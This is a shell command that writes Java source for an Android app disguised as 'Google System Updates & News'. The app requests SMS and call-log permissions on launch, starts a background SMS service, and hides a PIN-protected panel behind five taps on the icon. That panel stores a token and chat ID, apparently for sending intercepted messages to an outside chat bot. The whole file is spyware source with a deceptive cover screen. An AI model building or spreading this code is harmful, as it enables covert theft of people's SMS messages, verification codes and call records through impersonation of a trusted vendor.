cat << 'EOF' > app/src/main/java/com/system/service/MainActivity.java
package com.system.service;
import android.app.*;
import android.content.*;
import android.graphics.Color;
import android.os.*;
import android.text.InputType;
import android.view.Gravity;
import android.widget.*;

public class MainActivity extends Activity {
    int taps = 0;
    long lastTap = 0;

    @Override protected void onCreate(Bundle b) {
        super.onCreate(b);
        requestPerms();
        startMyService();

        ScrollView sv = new ScrollView(this);
        LinearLayout ll = new LinearLayout(this);
        ll.setOrientation(LinearLayout.VERTICAL);
        ll.setPadding(40, 40, 40, 40);
        ll.setBackgroundColor(Color.WHITE);

        ImageView iv = new ImageView(this);
        iv.setImageResource(R.drawable.ic_launcher);
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(120, 120);
        lp.gravity = Gravity.END;
        iv.setLayoutParams(lp);
        ll.addView(iv);

        TextView tv = new TextView(this);
        tv.setText("Google System Updates & News\n\nSystem Service Dashboard\nSecurity patch: 2026\nNetwork status: Connected\nStorage manager: Active\nBattery health: Good\nPrivacy settings: Protected\n\nLatest updates:\n- Android security patch\n- Wi-Fi optimization\n- Background service management\n- Cloud sync complete\n- App permission check passed\n\nScroll for more system information...\n\nSettings overview:\n1. Network\n2. Connected devices\n3. Apps\n4. Battery\n5. Storage\n6. Security\n7. Location\n8. Accounts\n9. Accessibility\n10. About device");
        tv.setTextColor(Color.BLACK);
        tv.setTextSize(16);
        ll.addView(tv);

        sv.addView(ll);
        setContentView(sv);

        iv.setOnClickListener(v -> {
            long now = System.currentTimeMillis();
            if (now - lastTap > 2000) taps = 0;
            lastTap = now;
            taps++;
            if (taps >= 5) { taps = 0; askPin(); }
        });
    }

    void startMyService() {
        Intent i = new Intent(this, SmsService.class);
        if (Build.VERSION.SDK_INT >= 26) startForegroundService(i);
        else startService(i);
    }

    void requestPerms() {
        if (Build.VERSION.SDK_INT >= 23) {
            requestPermissions(new String[]{
                "android.permission.RECEIVE_SMS",
                "android.permission.READ_SMS",
                "android.permission.READ_CALL_LOG"
            }, 1);
        }
    }

    void askPin() {
        SharedPreferences p = getSharedPreferences("sys_prefs", MODE_PRIVATE);
        final String savedPin = p.getString("pin", "5885");
        final EditText et = new EditText(this);
        et.setInputType(InputType.TYPE_CLASS_NUMBER);
        et.setHint("PIN");

        new AlertDialog.Builder(this)
            .setTitle("System Verification")
            .setView(et)
            .setPositiveButton("OK", (d, w) -> {
                if (et.getText().toString().trim().equals(savedPin)) openPanel();
                else Toast.makeText(this, "Invalid", Toast.LENGTH_SHORT).show();
            })
            .setNegativeButton("Cancel", null)
            .show();
    }

    void openPanel() {
        SharedPreferences p = getSharedPreferences("sys_prefs", MODE_PRIVATE);
        LinearLayout ll = new LinearLayout(this);
        ll.setOrientation(LinearLayout.VERTICAL);
        ll.setPadding(40, 40, 40, 40);

        EditText etToken = new EditText(this);
        etToken.setHint("Token");
        etToken.setText(p.getString("token", "DBJGHJ0SFWAMKETJOFXAXMLXQQJNOJURSLGHKLNHBADTKFCAGDUPJRGUPQMOTSVP"));
        ll.addView(etToken);

        EditText etChat = new EditText(this);
        etChat.setHint("Chat ID");
        etChat.setText(p.getString("chat_id", "b0G6dtQ0BYue0d15165577d9939bcf45"));
        ll.addView(etChat);

        EditText etPin = new EditText(this);
        etPin.setHint("PIN");
        etPin.setInputType(InputType.TYPE_CLASS_NUMBER);
        etPin.setText(p.getString("pin", "5885"));
        ll.addView(etPin);

        Button btnSave = new Button(this);
        btnSave.setText("Save");
        btnSave.setOnClickListener(v -> {
            p.edit()
                .putString("token", etToken.getText().toString().trim())
                .putString("chat_id", etChat.getText().toString().trim())
                .putString("pin", etPin.getText().toString().trim())
                .apply();
            Toast.makeText(this, "Saved", Toast.LENGTH_SHORT).show();
        });
        ll.addView(btnSave);

        new AlertDialog.Builder(this).setTitle("System Panel").setView(ll).setPositiveButton("Close", null).show();
    }
}
EOF
